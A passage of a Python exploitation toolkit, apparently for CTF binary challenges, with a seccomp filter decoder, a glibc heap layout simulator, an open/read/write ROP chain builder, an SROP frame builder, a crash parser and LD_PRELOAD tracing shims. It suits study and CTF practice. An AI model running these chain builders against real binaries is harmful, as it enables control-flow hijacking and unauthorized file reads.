        instructions = parse_seccomp_tools_table(seccomp_tools_output)
        source = "seccomp-tools-output"
    if not instructions and bpf_hex.strip():
        raw = bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", bpf_hex))
        instructions = [
            (raw[i], raw[i + 1], raw[i + 2], u32(raw[i + 4:i + 8]))
            for i in range(0, len(raw) - 7, 8)
        ]
        source = "bpf-hex"
    if not instructions and binary_path and binary_path.is_file():
        tool = shutil.which("seccomp-tools")
        if tool:
            try:
                proc = subprocess.run(
                    [tool, "dump", str(binary_path)],
                    stdin=subprocess.DEVNULL,
                    capture_output=True,
                    text=True,
                    timeout=max(1.0, float(timeout)),
                    cwd=str(binary_path.parent),
                )
                text = (proc.stdout or "") + (proc.stderr or "")
                instructions = parse_seccomp_tools_table(text)
                if instructions:
                    source = "seccomp-tools"
            except (OSError, subprocess.SubprocessError):
                pass
        if not instructions:
            instructions = _scan_bpf_in_binary(binary_path)
            source = "binary-scan"
    if not instructions:
        return {
            "ok": False,
            "error": "no seccomp BPF program found",
            "hint": "pass bpf_hex, seccomp_tools_output, or a binary with an installed filter",
        }
    result = decode_bpf(instructions)
    result["source"] = source
    result["binary"] = str(binary_path) if binary_path else ""
    return result


# --------------------------------------------------------------------------- #
# heap layout simulator
# --------------------------------------------------------------------------- #

MALLOC_ALIGN = 0x10
MINSIZE = 0x20
TCACHE_MAX = 0x410
TCACHE_BINS = 64
TCACHE_COUNT = 7
FASTBIN_MAX = 0x80
FASTBIN_COUNT = 7

_ALLOCATED = "allocated"
_FREE = "free"


def request_to_chunk(size: int) -> int:
    size = max(0, int(size))
    return max(MINSIZE, (size + 8 + MALLOC_ALIGN - 1) & ~(MALLOC_ALIGN - 1))


def _tcache_index(chunk_size: int) -> int | None:
    if chunk_size < MINSIZE or chunk_size > TCACHE_MAX:
        return None
    index = (chunk_size - MINSIZE) // MALLOC_ALIGN
    return index if 0 <= index < TCACHE_BINS else None


class _HeapSim:
    def __init__(self, *, base: int = 0x555555559000, include_tcache_struct: bool = True):
        self.base = int(base)
        self.chunks: dict[str, dict[str, Any]] = {}
        self.addr_order: list[str] = []
        self.tcache: list[list[str]] = [[] for _ in range(TCACHE_BINS)]
        self.fastbins: dict[int, list[str]] = {}
        self.small: dict[int, list[str]] = {}
        self.large: list[str] = []
        self.unsorted: list[str] = []
        self.events: list[dict[str, Any]] = []
        self.warnings: list[str] = []
        self.next_addr = self.base
        if include_tcache_struct:
            self._new_chunk("tcache_perthread", 0x290, _ALLOCATED, note="tcache bookkeeping")
        self.top = {"addr": self.next_addr, "size": 0x21000}

    # -- address helpers ---------------------------------------------------
    def _alloc_at(self, addr: int, size: int) -> int:
        return int(addr) + 0x10

    def _new_chunk(self, cid: str, size: int, state: str, *, addr: int | None = None, note: str = "") -> dict[str, Any]:
        chunk_size = request_to_chunk(size) if size < MINSIZE else int(size)
        chunk_size = max(MINSIZE, (chunk_size + MALLOC_ALIGN - 1) & ~(MALLOC_ALIGN - 1))
        if addr is None:
            addr = self.next_addr
            self.next_addr += chunk_size
        user = self._alloc_at(addr, chunk_size)
        chunk = {
            "id": cid,
            "addr": int(addr),
            "user": user,
            "size": chunk_size,
            "request": max(0, int(size)),
            "state": state,
            "bin": "",
            "note": note,
            "prev_size": 0,
            "reused_from": "",
        }
        self.chunks[cid] = chunk
        self.addr_order.append(cid)
        self.addr_order.sort(key=lambda key: self.chunks[key]["addr"])
        return chunk

    def _neighbors(self, cid: str) -> tuple[str | None, str | None]:
        chunk = self.chunks[cid]
        prev_id = None
        next_id = None
        for other in self.addr_order:
            if other == cid:
                continue
            if self.chunks[other]["addr"] < chunk["addr"]:
                prev_id = other
            elif next_id is None:
                next_id = other
        return prev_id, next_id

    def _remove_from_bins(self, cid: str) -> None:
        for items in self.tcache:
            if cid in items:
                items.remove(cid)
        for items in self.fastbins.values():
            if cid in items:
                items.remove(cid)
        for items in self.small.values():
            if cid in items:
                items.remove(cid)
        if cid in self.large:
            self.large.remove(cid)
        if cid in self.unsorted:
            self.unsorted.remove(cid)

    def _set_bin(self, cid: str, name: str) -> None:
        self._remove_from_bins(cid)
        self.chunks[cid]["bin"] = name
        if name == "unsorted":
            self.unsorted.append(cid)
        elif name.startswith("small:"):
            self.small.setdefault(int(name.split(":")[1]), []).append(cid)
        elif name == "large":
            self.large.append(cid)
        elif name.startswith("fastbin:"):
            self.fastbins.setdefault(int(name.split(":")[1]), []).append(cid)
        elif name.startswith("tcache:"):
            index = int(name.split(":")[1])
            self.tcache[index].append(cid)

    # -- operations --------------------------------------------------------
    def malloc(self, cid: str, size: int) -> dict[str, Any]:
        request = int(size)
        chunk_size = request_to_chunk(request)
        event = {"op": "malloc", "id": cid, "request": request, "chunk_size": chunk_size}
        # 1. tcache
        index = _tcache_index(chunk_size)
        if index is not None and self.tcache[index]:
            victim = self.tcache[index].pop()
            self.chunks[victim]["state"] = _ALLOCATED
            self.chunks[victim]["bin"] = ""
            if victim != cid:
                self.chunks[cid] = self.chunks.pop(victim)
                self.chunks[cid]["id"] = cid
                self.chunks[cid]["reused_from"] = victim
                self.addr_order[self.addr_order.index(victim)] = cid
            event.update({"source": "tcache", "addr": self.chunks[cid]["addr"], "user": self.chunks[cid]["user"]})
            self.events.append(event)
            return self.chunks[cid]
        # 2. fastbin exact
        if chunk_size <= FASTBIN_MAX and self.fastbins.get(chunk_size):
            victim = self.fastbins[chunk_size].pop()
            self.chunks[victim]["state"] = _ALLOCATED
            self.chunks[victim]["bin"] = ""
            if victim != cid:
                self.chunks[cid] = self.chunks.pop(victim)
                self.chunks[cid]["id"] = cid
                self.chunks[cid]["reused_from"] = victim
                self.addr_order[self.addr_order.index(victim)] = cid
            event.update({"source": "fastbin", "addr": self.chunks[cid]["addr"], "user": self.chunks[cid]["user"]})
            self.events.append(event)
            return self.chunks[cid]
        # 3. smallbin exact
        if self.small.get(chunk_size):
            victim = self.small[chunk_size].pop(0)
            self.chunks[victim]["state"] = _ALLOCATED
            self.chunks[victim]["bin"] = ""
            if victim != cid:
                self.chunks[cid] = self.chunks.pop(victim)
                self.chunks[cid]["id"] = cid
                self.chunks[cid]["reused_from"] = victim
                self.addr_order[self.addr_order.index(victim)] = cid
            event.update({"source": "smallbin", "addr": self.chunks[cid]["addr"], "user": self.chunks[cid]["user"]})
            self.events.append(event)
            return self.chunks[cid]
        # 4. unsorted: first fit with split at the start
        for victim in list(self.unsorted):
            chunk = self.chunks[victim]
            if chunk["size"] >= chunk_size:
                self._remove_from_bins(victim)
                self.chunks[victim]["state"] = _ALLOCATED
                self.chunks[victim]["bin"] = ""
                remainder = chunk["size"] - chunk_size
                if remainder >= MINSIZE:
                    chunk["size"] = chunk_size
                    rem_id = f"{victim}#rem"
                    rem = self._new_chunk(rem_id, remainder, _FREE, addr=chunk["addr"] + chunk_size, note="split remainder")
                    self._set_bin(rem_id, "unsorted")
                if victim != cid:
                    self.chunks[cid] = self.chunks.pop(victim)
                    self.chunks[cid]["id"] = cid
                    self.chunks[cid]["reused_from"] = victim
                    self.addr_order[self.addr_order.index(victim)] = cid
                event.update({"source": "unsorted", "addr": self.chunks[cid]["addr"], "user": self.chunks[cid]["user"]})
                self.events.append(event)
                return self.chunks[cid]
        # 5. top
        if self.top["size"] >= chunk_size:
            addr = self.top["addr"]
            self.top["addr"] += chunk_size
            self.top["size"] -= chunk_size
            chunk = self._new_chunk(cid, chunk_size, _ALLOCATED, addr=addr, note="from top")
            event.update({"source": "top", "addr": chunk["addr"], "user": chunk["user"]})
            self.events.append(event)
            return chunk
        self.warnings.append(f"malloc({cid}, {request:#x}) failed: no space")
        event["error"] = "out of memory"
        self.events.append(event)
        raise PwnError("simulated malloc failed (out of memory)")

    def free(self, cid: str) -> dict[str, Any]:
        if cid not in self.chunks:
            raise PwnError(f"free of unknown chunk {cid!r}")
        chunk = self.chunks[cid]
        if chunk["state"] != _ALLOCATED:
            self.warnings.append(f"double free of {cid}")
        chunk["state"] = _FREE
        event = {"op": "free", "id": cid, "chunk_size": chunk["size"], "addr": chunk["addr"]}
        index = _tcache_index(chunk["size"])
        if index is not None and len(self.tcache[index]) < TCACHE_COUNT:
            self._set_bin(cid, f"tcache:{index}")
            event["bin"] = "tcache"
            self.events.append(event)
            return chunk
        if chunk["size"] <= FASTBIN_MAX and len(self.fastbins.get(chunk["size"], [])) < FASTBIN_COUNT:
            self._set_bin(cid, f"fastbin:{chunk['size']}")
            event["bin"] = "fastbin"
            self.events.append(event)
            return chunk
        # consolidate forward (skip top)
        prev_id, next_id = self._neighbors(cid)
        if next_id and self.chunks[next_id]["state"] == _FREE and next_id not in self.unsorted:
            self._remove_from_bins(next_id)
            chunk["size"] += self.chunks[next_id]["size"]
            del self.chunks[next_id]
            self.addr_order.remove(next_id)
            self.warnings.append(f"{cid} merged with forward neighbor {next_id}")
        # merge forward into top
        prev_id, next_id = self._neighbors(cid)
        if next_id is None and chunk["addr"] + chunk["size"] == self.top["addr"]:
            self.top["addr"] = chunk["addr"]
            self.top["size"] += chunk["size"]
            del self.chunks[cid]
            self.addr_order.remove(cid)
            event["bin"] = "top"
            self.events.append(event)
            return {"id": cid, "merged_top": True}
        # consolidate backward
        if prev_id and self.chunks[prev_id]["state"] == _FREE and prev_id in self.unsorted:
            self._remove_from_bins(prev_id)
            self.chunks[prev_id]["size"] += chunk["size"]
            del self.chunks[cid]
            self.addr_order.remove(cid)
            cid = prev_id
            self.warnings.append(f"merged backward into {cid}")
        self._set_bin(cid, "unsorted")
        event["bin"] = "unsorted"
        self.events.append(event)
        return self.chunks[cid]

    def snapshot(self) -> dict[str, Any]:
        chunks = []
        for cid in self.addr_order:
            chunk = self.chunks[cid]
            chunks.append(
                {
                    "id": cid,
                    "addr": chunk["addr"],
                    "user": chunk["user"],
                    "size": chunk["size"],
                    "request": chunk["request"],
                    "state": chunk["state"],
                    "bin": chunk["bin"],
                    "note": chunk["note"],
                    "reused_from": chunk.get("reused_from", ""),
                }
            )
        tcache = {
            hex(MINSIZE + index * MALLOC_ALIGN): len(items)
            for index, items in enumerate(self.tcache)
            if items
        }
        tcache_entries = {
            hex(MINSIZE + index * MALLOC_ALIGN): [self.chunks[cid]["user"] for cid in items]
            for index, items in enumerate(self.tcache)
            if items
        }
        return {
            "chunks": chunks,
            "tcache": tcache,
            "tcache_entries": tcache_entries,
            "fastbins": {
                hex(size): [self.chunks[cid]["user"] for cid in items]
                for size, items in self.fastbins.items()
                if items
            },
            "unsorted": [self.chunks[cid]["user"] for cid in self.unsorted],
            "small": {hex(size): len(items) for size, items in self.small.items() if items},
            "large_count": len(self.large),
            "top": {"addr": self.top["addr"], "size": self.top["size"]},
            "warnings": list(self.warnings),
        }


def heap_sim(
    ops: list[dict[str, Any]],
    *,
    base: int = 0x555555559000,
    include_tcache_struct: bool = True,
) -> dict[str, Any]:
    """Simulate a sequence of malloc/free operations and return the layout.

    Each op is ``{"op": "malloc", "size": 0x20, "id": "A"}`` or
    ``{"op": "free", "id": "A"}``. The model covers tcache, fastbins, the
    unsorted bin, small-bin exact fits, split remainders, and top consolidation;
    it is intentionally a teaching/planning model, not a bit-exact allocator.
    """
    if not isinstance(ops, list) or not ops:
        raise PwnError("ops must be a non-empty list")
    sim = _HeapSim(base=base, include_tcache_struct=include_tcache_struct)
    trace = []
    for index, op in enumerate(ops):
        if not isinstance(op, dict):
            raise PwnError(f"op #{index} is not an object")
        kind = str(op.get("op") or "").lower()
        cid = str(op.get("id") or f"chunk{index}")
        if kind in ("malloc", "alloc", "carve"):
            chunk = sim.malloc(cid, int(op.get("size", 0)))
        elif kind in ("free", "efface"):
            chunk = sim.free(cid)
        else:
            raise PwnError(f"op #{index} has unsupported op {kind!r}")
        trace.append(
            {
                "index": index,
                "op": kind,
                "id": cid,
                "addr": chunk.get("addr"),
                "user": chunk.get("user"),
                "size": chunk.get("size"),
            }
        )
    snap = sim.snapshot()
    snap["trace"] = trace
    snap["model"] = "glibc tcache/fastbin/unsorted/top (approximate)"
    # Convenience pairwise deltas for adjacent allocations.
    deltas = []
    ordered = snap["chunks"]
    for left, right in zip(ordered, ordered[1:]):
        deltas.append(
            {
                "from": left["id"],
                "to": right["id"],
                "user_delta": right["user"] - left["user"],
                "chunk_delta": right["addr"] - left["addr"],
            }
        )
    snap["adjacent"] = deltas
    return snap


# --------------------------------------------------------------------------- #
# ORW chain builder
# --------------------------------------------------------------------------- #


def _pick_gadget(
    gadgets: dict[str, Any],
    prefs: list[str],
) -> tuple[str, dict[str, Any]] | None:
    for name in prefs:
        item = gadgets.get(name)
        if not item:
            continue
        if isinstance(item, list) and item:
            return name, item[0]
        if isinstance(item, dict):
            return name, item
    return None


def build_orw_chain(
    profile: dict[str, Any],
    paths: Iterable[str],
    *,
    chain_addr: int | None = None,
    data_addr: int | None = None,
    read_len: int = 0x200,
    write_fd: int = 1,
    target_fd: int = 3,
    close_between: bool = True,
    align: bool = True,
) -> dict[str, Any]:
    """Build a seccomp-safe open/read/write ROP chain from a libc profile.

    ``profile`` is the output of :func:`profile_from_file` /
    :func:`profile_from_reader` (``gadget_table`` or ``gadgets``). If
    ``chain_addr`` is given, path strings and the read buffer are placed after
    the chain on the same stack blob. ``data_addr`` places them at a separate
    writable address instead.
    """
    gadgets = profile.get("gadget_table") or profile.get("gadgets") or {}
    # Normalize the summary form {name: {offset,...}} into lists.
    normalized: dict[str, list[dict[str, Any]]] = {}
    for name, item in gadgets.items():
        if isinstance(item, list):
            normalized[name] = item
        elif isinstance(item, dict):
            normalized[name] = [item]
    gadgets = normalized

    rdi = _pick_gadget(gadgets, ["pop rdi; ret"])
    rsi = _pick_gadget(
        gadgets,
        [
            "pop rsi; ret",
            "pop rsi; pop r15; ret",
            "pop rsi; pop rbp; ret",
            "pop rsi; pop rbx; ret",
            "pop rsi; pop r12; ret",
        ],
    )
    rdx = _pick_gadget(
        gadgets,
        ["pop rdx; ret", "pop rdx; pop rbx; ret", "pop rdx; pop rbp; ret", "pop rdx; pop r12; ret"],
    )
    rax = _pick_gadget(gadgets, ["pop rax; ret"])
    syscall = _pick_gadget(gadgets, ["syscall; ret"])
    xchg = _pick_gadget(gadgets, ["xchg rdx, rax; ret"])
    if not rdi or not rax:
        return {
            "ok": False,
            "error": "missing core gadgets (pop rdi; ret and pop rax; ret)",
            "available": sorted(gadgets),
        }
    if not syscall:
        return {
            "ok": False,
            "error": "missing syscall; ret gadget",
            "hint": "use SROP or find a syscall sequence in the dumped libc",
            "available": sorted(gadgets),
        }
    if not rdx and not xchg:
        return {
            "ok": False,
            "error": "missing pop rdx (or xchg rdx, rax) gadget",
            "available": sorted(gadgets),
        }
    if not rsi:
        return {
            "ok": False,
            "error": "missing pop rsi gadget",
            "available": sorted(gadgets),
        }

    chain: list[int] = []
    notes: list[str] = []
    if align and chain_addr is not None and ((int(chain_addr) + 8) & 0xF) != 0:
        ret = _pick_gadget(gadgets, ["ret"])
        if ret:
            chain.append(int(ret[1]["offset"]))
            notes.append("alignment ret")

    def emit(value: int, note: str = "") -> None:
        chain.append(int(value) & 0xFFFFFFFFFFFFFFFF)
        if note:
            notes.append(note)

    def set_rdx(value: int, note: str) -> None:
        if rdx:
            emit(int(rdx[1]["offset"]), f"{rdx[0]} ({note})")
            emit(value, f"rdx={value}")
        else:
            emit(int(rax[1]["offset"]), f"{rax[0]} (xchg rdx)")
            emit(value, f"rax={value} (will become rdx)")
            emit(int(xchg[1]["offset"]), f"{xchg[0]}")

    def set_reg(reg: tuple[str, dict[str, Any]], value: int, label: str) -> None:
        emit(int(reg[1]["offset"]), f"{reg[0]} ({label})")
        emit(value, f"{label}={value:#x}" if isinstance(value, int) else label)
        extra = int(reg[1].get("extra", 0))
        for _ in range(extra):
            emit(0, "junk for extra pop")

    path_list = [str(p) for p in paths]
    if not path_list:
        path_list = ["flag"]
    # Placeholders are patched after the chain length is known.
    path_slots: list[int] = []
    buf_slots: list[int] = []

    for path in path_list:
        # open(path, 0)
        set_reg(rdi, 0, f"path:{path}")
        path_slots.append(len(chain) - 1)
        set_reg(rsi, 0, "open flags")
        if rdx:
            set_rdx(0, "open mode")
        emit(int(rax[1]["offset"]), "pop rax (open)")
        emit(2, "SYS_open")
        emit(int(syscall[1]["offset"]), "syscall; ret")
        # read(3, buf, read_len)
        set_reg(rdi, target_fd, "fd")
        set_reg(rsi, 0, "buf")
        buf_slots.append(len(chain) - 1)
        set_rdx(read_len, "read len")
        emit(int(rax[1]["offset"]), "pop rax (read)")
        emit(0, "SYS_read")
        emit(int(syscall[1]["offset"]), "syscall; ret")
        # write(1, buf, read_len)
        set_reg(rdi, write_fd, "stdout")
        set_reg(rsi, 0, "buf")
        buf_slots.append(len(chain) - 1)
        set_rdx(read_len, "write len")
        emit(int(rax[1]["offset"]), "pop rax (write)")
        emit(1, "SYS_write")
        emit(int(syscall[1]["offset"]), "syscall; ret")
        if close_between:
            set_reg(rdi, target_fd, "fd")
            emit(int(rax[1]["offset"]), "pop rax (close)")
            emit(3, "SYS_close")
            emit(int(syscall[1]["offset"]), "syscall; ret")
    # exit(0)
    set_reg(rdi, 0, "exit code")
    emit(int(rax[1]["offset"]), "pop rax (exit)")
    emit(60, "SYS_exit")
    emit(int(syscall[1]["offset"]), "syscall; ret")

    # Compute data layout.
    data_offsets: dict[str, int] = {}
    if data_addr is not None:
        cursor = int(data_addr)
    elif chain_addr is not None:
        cursor = int(chain_addr) + len(chain) * 8 + 8
        cursor = (cursor + 7) & ~7
    else:
        cursor = None
    if cursor is not None:
        for path in path_list:
            data_offsets[path] = cursor
            cursor += len(path) + 1
            cursor = (cursor + 7) & ~7
        buf_offset = cursor
        cursor += read_len
    else:
        buf_offset = None
    # Patch path slots and buf slots.
    for slot, path in zip(path_slots, path_list):
        if data_offsets.get(path) is not None:
            chain[slot] = data_offsets[path]
    for slot in buf_slots:
        if buf_offset is not None:
            chain[slot] = buf_offset

    blob = b"".join(p64(value) for value in chain)
    strings = b""
    if data_offsets:
        base_cursor = int(chain_addr) + len(chain) * 8 + 8 if data_addr is None else int(data_addr)
        base_cursor = (base_cursor + 7) & ~7
        raw = bytearray()
        for path in path_list:
            raw += path.encode() + b"\0"
            while (base_cursor + len(raw)) % 8:
                raw += b"\0"
        raw += b"\0" * read_len
        strings = bytes(raw)
        blob += strings
    return {
        "ok": True,
        "path_count": len(path_list),
        "chain_words": len(chain),
        "chain": [
            {"index": i, "qword": value, "hex": f"0x{value:016x}", "note": notes[i] if i < len(notes) else ""}
            for i, value in enumerate(chain)
        ],
        "blob_hex": blob.hex(),
        "blob_len": len(blob),
        "layout": {
            "chain_addr": chain_addr,
            "data_addr": data_addr,
            "paths": {path: data_offsets.get(path) for path in path_list},
            "buf": buf_offset,
            "read_len": read_len,
        },
        "gadgets": {
            "pop_rdi": rdi[0],
            "pop_rsi": rsi[0],
            "pop_rdx": rdx[0] if rdx else "",
            "pop_rax": rax[0],
            "syscall": syscall[0],
            "xchg_rdx_rax": xchg[0] if xchg else "",
        },
        "notes": "Place the chain at chain_addr, then run the normal exit/descend path.",
    }


# --------------------------------------------------------------------------- #
# crash report parsing
# --------------------------------------------------------------------------- #

_CRASH_RE = re.compile(
    r"CRASH\s+sig=(?P<sig>-?\d+)\s+addr=(?P<addr>0x[0-9a-fA-F]+)\s+"
    r"RIP=(?P<rip>0x[0-9a-fA-F]+)\s+RSP=(?P<rsp>0x[0-9a-fA-F]+)\s+"
    r"RBP=(?P<rbp>0x[0-9a-fA-F]+)\s+RAX=(?P<rax>0x[0-9a-fA-F]+)\s+"
    r"RDI=(?P<rdi>0x[0-9a-fA-F]+)\s+RSI=(?P<rsi>0x[0-9a-fA-F]+)\s+"
    r"RDX=(?P<rdx>0x[0-9a-fA-F]+)"
)


def parse_crash_report(text: str) -> dict[str, Any]:
    match = _CRASH_RE.search(text or "")
    if not match:
        return {"ok": False, "error": "no CRASH line found", "raw": (text or "")[-4000:]}
    values = {key: int(value, 16) if value.startswith("0x") else int(value) for key, value in match.groupdict().items()}
    rip = values["rip"]
    diagnosis = []
    if values["sig"] == 11:
        if rip == 0:
            diagnosis.append("RIP=0: a function pointer or return address was overwritten with zero.")
        elif rip < 0x1000000:
            diagnosis.append(
                "RIP is a small value: it looks like a raw gadget/libc offset. "
                "Add the libc or PIE base to gadget addresses."
            )
        elif rip < 0x10000000000:
            diagnosis.append("RIP is below the usual PIE/libc range; check the base and endianness.")
        else:
            fault = values["addr"]
            if fault:
                diagnosis.append(
                    f"RIP is in a mapped high address but the fault address is {fault:#x}: "
                    "this is a data access, not a control-flow hijack. Inspect RAX/RDI/RSI/RDX "
                    "and the instruction at RIP."
                )
                if values["rax"] == fault:
                    diagnosis.append("RAX equals the fault address; the chain dereferenced a bad pointer.")
            else:
                diagnosis.append(
                    "RIP is in a high mapping and the fault address is 0: inspect the dereferenced "
                    "pointer and the qword before RSP."
                )
    elif values["sig"] == 31:
        diagnosis.append("SIGSYS: seccomp killed a disallowed syscall; run pwn_seccomp_decode.")
    elif values["sig"] == 6:
        diagnosis.append("SIGABRT: glibc detected heap corruption, double free, or a fortify check.")
    elif values["sig"] == 4:
        diagnosis.append("SIGILL: execution reached non-code data or a bad gadget offset.")
    if "RIP is a small value" in " ".join(diagnosis):
        diagnosis.append("Expected chain slot: qword at RSP-8 is the return address that was just consumed.")
    return {
        "ok": True,
        "signal": values["sig"],
        "fault_addr": values["addr"],
        "registers": {key.upper(): values[key] for key in ("rip", "rsp", "rbp", "rax", "rdi", "rsi", "rdx")},
        "diagnosis": diagnosis,
        "backtrace": [
            line
            for line in (text or "").splitlines()
            if re.match(r"^#\d+\s", line.strip())
        ][:20],
        "raw": (text or "")[-4000:],
    }


# --------------------------------------------------------------------------- #
# optional pwntools extras
# --------------------------------------------------------------------------- #


def pwntools_available() -> bool:
    try:
        import pwnlib  # noqa: F401

        return True
    except Exception:
        return False


def srop_frame(regs: dict[str, int]) -> bytes:
    """Build an x86-64 rt_sigframe ucontext for pwntools-style SROP.

    The returned bytes are the ucontext (starting at uc_flags). Place them 8
    bytes after the ``syscall`` instruction address; the qword immediately
    before the frame is ``pretcode``. Registers not supplied default to 0.
    """
    frame = bytearray(0xF8)
    # uc_flags, uc_link, uc_stack (ss_sp/flags/size)
    struct.pack_into("<Q", frame, 0x00, 0)  # uc_flags
    struct.pack_into("<Q", frame, 0x08, 0)  # uc_link
    struct.pack_into("<Q", frame, 0x10, 0)  # ss_sp
    struct.pack_into("<I", frame, 0x18, 0)  # ss_flags
    struct.pack_into("<Q", frame, 0x20, 0)  # ss_size
    order = [
        ("r8", 0x28), ("r9", 0x30), ("r10", 0x38), ("r11", 0x40),
        ("r12", 0x48), ("r13", 0x50), ("r14", 0x58), ("r15", 0x60),
        ("rdi", 0x68), ("rsi", 0x70), ("rbp", 0x78), ("rbx", 0x80),
        ("rdx", 0x88), ("rax", 0x90), ("rcx", 0x98), ("rsp", 0xA0),
        ("rip", 0xA8), ("eflags", 0xB0),
    ]
    for name, offset in order:
        struct.pack_into("<Q", frame, offset, int(regs.get(name, 0)) & 0xFFFFFFFFFFFFFFFF)
    return bytes(frame)


def heap_trace_source() -> str:
    """LD_PRELOAD logger for malloc/free/calloc/realloc calls."""
    return r"""
#define _GNU_SOURCE
#include <dlfcn.h>
#include <unistd.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdint.h>
#include <fcntl.h>
#include <stdlib.h>
#include <string.h>

static void *(*real_malloc)(size_t) = NULL;
static void (*real_free)(void *) = NULL;
static void *(*real_calloc)(size_t, size_t) = NULL;
static void *(*real_realloc)(void *, size_t) = NULL;
static __thread int in_hook = 0;
static int logfd = -1;

static void logline(const char *fmt, ...) {
    if (logfd < 0) return;
    char buf[256];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n > 0) { ssize_t r = write(logfd, buf, (size_t)n); (void)r; }
}

__attribute__((constructor)) static void heap_log_init(void) {
    in_hook = 1;
    real_malloc = dlsym(RTLD_NEXT, "malloc");
    real_free = dlsym(RTLD_NEXT, "free");
    real_calloc = dlsym(RTLD_NEXT, "calloc");
    real_realloc = dlsym(RTLD_NEXT, "realloc");
    in_hook = 0;
    char comm[64] = {0};
    int fd = open("/proc/self/comm", O_RDONLY);
    if (fd >= 0) {
        ssize_t n = read(fd, comm, sizeof(comm) - 1);
        close(fd);
        if (n > 0) comm[n] = 0;
    }
    int cfd = open("/work/heap_comm.log", O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (cfd >= 0) { ssize_t w = write(cfd, comm, strlen(comm)); (void)w; close(cfd); }
    const char *target = getenv("CTF_HEAP_TARGET");
    if (target && *target) {
        if (strncmp(comm, target, strlen(target)) != 0 && strstr(comm, "ld-linux") == NULL) return;
    } else if (strstr(comm, "python") || strstr(comm, "bash") || strstr(comm, "gcc") ||
               strstr(comm, "cc1") || strstr(comm, "ld") || strncmp(comm, "sh", 2) == 0 ||
               strncmp(comm, "as", 2) == 0 || strstr(comm, "collect") ||
               strstr(comm, "timeout") || strstr(comm, "cat") || strstr(comm, "tail")) {
        return;
    }
    logfd = open("/work/heap.log", O_WRONLY | O_CREAT | O_APPEND, 0666);
}

void *malloc(size_t n) {
    if (!real_malloc) {
        if (in_hook) return NULL;
        in_hook = 1; real_malloc = dlsym(RTLD_NEXT, "malloc"); in_hook = 0;
    }
    void *p = real_malloc(n);
    logline("ALLOC %p %zu\n", p, n);
    return p;
}
void free(void *p) {
    if (!real_free) {
        if (in_hook) { return; }
        in_hook = 1; real_free = dlsym(RTLD_NEXT, "free"); in_hook = 0;
    }
    logline("FREE %p\n", p);
    real_free(p);
}
void *calloc(size_t a, size_t b) {
    if (!real_calloc) {
        if (in_hook) return NULL;
        in_hook = 1; real_calloc = dlsym(RTLD_NEXT, "calloc"); in_hook = 0;
    }
    void *p = real_calloc(a, b);
    logline("ALLOC %p %zu\n", p, a * b);
    return p;
}
void *realloc(void *q, size_t n) {
    if (!real_realloc) {
        if (in_hook) return NULL;
        in_hook = 1; real_realloc = dlsym(RTLD_NEXT, "realloc"); in_hook = 0;
    }
    void *p = real_realloc(q, n);
    logline("REALLOC %p %p %zu\n", q, p, n);
    return p;
}
"""


def parse_heap_log(text: str, *, max_events: int = 2000) -> dict[str, Any]:
    """Parse the LD_PRELOAD heap log into allocations and address deltas."""
    events: list[dict[str, Any]] = []
    live: dict[int, dict[str, Any]] = {}
    for line in (text or "").splitlines():
        parts = line.split()
        if not parts:
            continue
        if parts[0] == "ALLOC" and len(parts) >= 3:
            try:
                addr = int(parts[1], 16)
                size = int(parts[2])
            except ValueError:
                continue
            item = {
                "user": addr,
                "request": size,
                "chunk_size": request_to_chunk(size),
                "state": "allocated",
            }
            live[addr] = item
            events.append({"op": "malloc", "user": addr, "request": size, **item})
        elif parts[0] == "FREE" and len(parts) >= 2:
            try:
                addr = int(parts[1], 16)
            except ValueError:
                continue
            item = live.pop(addr, None)
            events.append(
                {
                    "op": "free",
                    "user": addr,
                    "request": (item or {}).get("request"),
                    "chunk_size": (item or {}).get("chunk_size"),
                    "state": "freed",
                }
            )
        elif parts[0] == "REALLOC" and len(parts) >= 4:
            try:
                old = int(parts[1], 16)
                new = int(parts[2], 16)
                size = int(parts[3])
            except ValueError:
                continue
            live.pop(old, None)
            item = {
                "user": new,
                "request": size,
                "chunk_size": request_to_chunk(size),
                "state": "allocated",
            }
            live[new] = item
            events.append({"op": "realloc", "old": old, "user": new, "request": size, **item})
    ordered = sorted(live.values(), key=lambda item: item["user"])
    for item in ordered:
        item["offset_from_first"] = item["user"] - ordered[0]["user"] if ordered else 0
    adjacent = []
    for left, right in zip(ordered, ordered[1:]):
        adjacent.append(
            {
                "from": left["user"],
                "to": right["user"],
                "delta": right["user"] - left["user"],
                "left_request": left["request"],
                "right_request": right["request"],
            }
        )
    truncated = len(events) > max_events
    return {
        "ok": True,
        "events": events[-max_events:] if truncated else events,
        "live": ordered,
        "adjacent": adjacent,
        "event_count": len(events),
        "live_count": len(ordered),
        "truncated": truncated,
        "warnings": [],
    }


def crash_preload_source() -> str:
    return r"""
#define _GNU_SOURCE
#include <signal.h>
#include <ucontext.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <string.h>

static void handler(int sig, siginfo_t *si, void *ctx) {
    ucontext_t *uc = (ucontext_t *)ctx;
    greg_t *g = uc->uc_mcontext.gregs;
    int fd = open("/work/crash.txt", O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (fd < 0) fd = 2;
    dprintf(fd, "CRASH sig=%d addr=%p RIP=0x%llx RSP=0x%llx RBP=0x%llx "
                "RAX=0x%llx RDI=0x%llx RSI=0x%llx RDX=0x%llx\n",
            sig, si ? si->si_addr : 0,
            (unsigned long long)g[REG_RIP], (unsigned long long)g[REG_RSP],
            (unsigned long long)g[REG_RBP], (unsigned long long)g[REG_RAX],
            (unsigned long long)g[REG_RDI], (unsigned long long)g[REG_RSI],
            (unsigned long long)g[REG_RDX]);
    close(fd);
    _exit(128 + sig);
}

__attribute__((constructor)) static void install(void) {
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_sigaction = handler;
    sa.sa_flags = SA_SIGINFO;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGABRT, &sa, NULL);
    sigaction(SIGILL, &sa, NULL);
    sigaction(SIGSYS, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);
    sigaction(SIGFPE, &sa, NULL);
}
"""
